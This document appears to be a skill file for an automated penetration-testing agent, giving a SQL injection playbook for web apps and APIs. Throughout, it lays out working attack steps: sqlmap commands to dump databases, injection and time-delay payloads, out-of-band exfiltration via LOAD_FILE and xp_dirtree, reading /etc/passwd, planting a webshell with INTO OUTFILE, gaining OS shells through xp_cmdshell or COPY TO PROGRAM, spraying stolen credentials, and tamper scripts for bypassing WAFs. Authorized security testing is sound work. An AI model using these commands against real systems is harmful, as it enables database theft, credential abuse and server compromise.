---
name: web-sqli
description: SQL injection detection→exploitation→proof for web apps and APIs. Use when a parameter reaches a DB query, when input triggers a SQL error / boolean or time differential, or during VULN-ASSESSMENT/EXPLOITATION on a web target. Triggers - sql syntax error, ORA-/MySQL/psql/SQLite error string, ' or 1=1, order by, sleep-based delay, login bypass, id/search/filter param.
tags: [vuln_assess, exploitation]
---

# SQL Injection

## When this fires
A param reaches a query; you see a SQL error, a boolean-differential (true≠false response), or a time delay on a payload. Also any login/search/id/sort param on a DB-backed app.

## Detect (tool-first, low-noise)
Drive detection with sqlmap, not by eye — it covers boolean/error/union/time/stack + gives an evidence chain:
```bash
sqlmap -u 'http://<t>/item?id=1' --batch --level 3 --risk 2 --random-agent | tee /tmp/sqlmap.txt
# non-standard transport (JSON body / RSC / GraphQL / custom headers): save the full request, then:
sqlmap -r /tmp/request.txt -p <param> --batch
```
Then `sqlmap_parse` on the output. A single manual probe (`'`, `' OR '1'='1' -- -`, `1 AND SLEEP(5)`) is a confirm poke ONLY — never the detection method or a payload sweep by hand.

## Decide
- Error shown → error-based / UNION (fastest data). Get column count: `ORDER BY N` until it breaks; find the reflected column; fingerprint DB (`@@version`, `version()`, `sqlite_version()`).
- No error but true≠false → boolean-blind. No differential but timing → time-blind (`SLEEP`/`WAITFOR DELAY`/`pg_sleep`/`dbms_pipe.receive_message`).
- No in-band channel → OOB (DNS/HTTP exfil) via `--dns-domain` / MySQL `LOAD_FILE(CONCAT('\\\\',...))`, MSSQL `xp_dirtree`.

## Exploit → PROVE IMPACT
```bash
sqlmap -r /tmp/request.txt -p <param> --batch --dbs           # list databases
sqlmap ... -D <db> --tables ; sqlmap ... -D <db> -T <tbl> --dump   # extract
# creds/secrets → add_credential + cred_spray; escalate where possible:
#  MySQL FILE priv → --file-read=/etc/passwd, INTO OUTFILE webshell in webroot
#  MSSQL sa → --os-shell (xp_cmdshell) ; PostgreSQL superuser → COPY ... TO PROGRAM / --os-shell
```
**Proof required:** a dumped row a benign query couldn't return (a canary/secret value), a read file (`/etc/passwd`), or `id` via os-shell. "sqlmap says injectable" is a lead, not proof.

## Tooling
`sqlmap` (`--batch --random-agent`, `-r` for weird transports, `--technique BEUSTQ`, `--tamper` for WAF) → `sqlmap_parse`. `nuclei` for known-CVE SQLi in a specific product → `nuclei_parse`.

## False positives / pitfalls
- 200-on-everything / WAF echo → confirm a TRUE vs FALSE differential, not just a reflected string.
- Time-blind on a slow app → use several sleep durations, compare.
- Auth/CSRF-gated param → pass the session (`--cookie`/`--headers`), satisfy CSRF, or use `-r`.

## 2024-2025 additions

### WAF bypass / modern tamper scripts
- **Cloudflare / Akamai / Imperva**: `space2comment`, `versionedmorekeywords`, `charencode`, `equaltolike`, `between` tamper scripts. `sqlmap --tamper=space2comment,versionedmorekeywords`.
- **ModSecurity CRS 3.4+**: Rule 942100/942110/942120/942130/942140/942150/942160/942170/942180/942190. Bypass via `--technique B` (boolean) + `--time-sec 10` + custom tamper.
- **`sqlmap --tamper=apache`** for Apache MySQL/PHP apps; `--tamper=charencode` for ASP/ASP.NET.

### New injection vectors (2024)
- **JSON/SOAP/GraphQL**: `sqlmap -r request.txt -p 'json.param'` — sqlmap 1.8+ auto-detects JSON/GraphQL params.
- **HTTP/2 request smuggling + SQLi**: Combine `smuggler` + `sqlmap` via `--proxy` for CL.TE/TE.CL desync.
- **NoSQL injection (MongoDB)**: `$where`, `$regex`, `$ne`, `$gt` operators in query params. `nosqlmap` / `sqlmap --technique=U` (union) limited.

### Tooling updates
- **sqlmap 1.8+** (2024): Better JSON/GraphQL support, `--batch-interactive`, `--crawl` improvements, `--wizard` mode.
- **NoSQLMap** / **mongoaudit**: Dedicated MongoDB injection/exploitation.
- **GraphQL Voyager / InQL**: Schema introspection + field fuzzing for GraphQL injection.
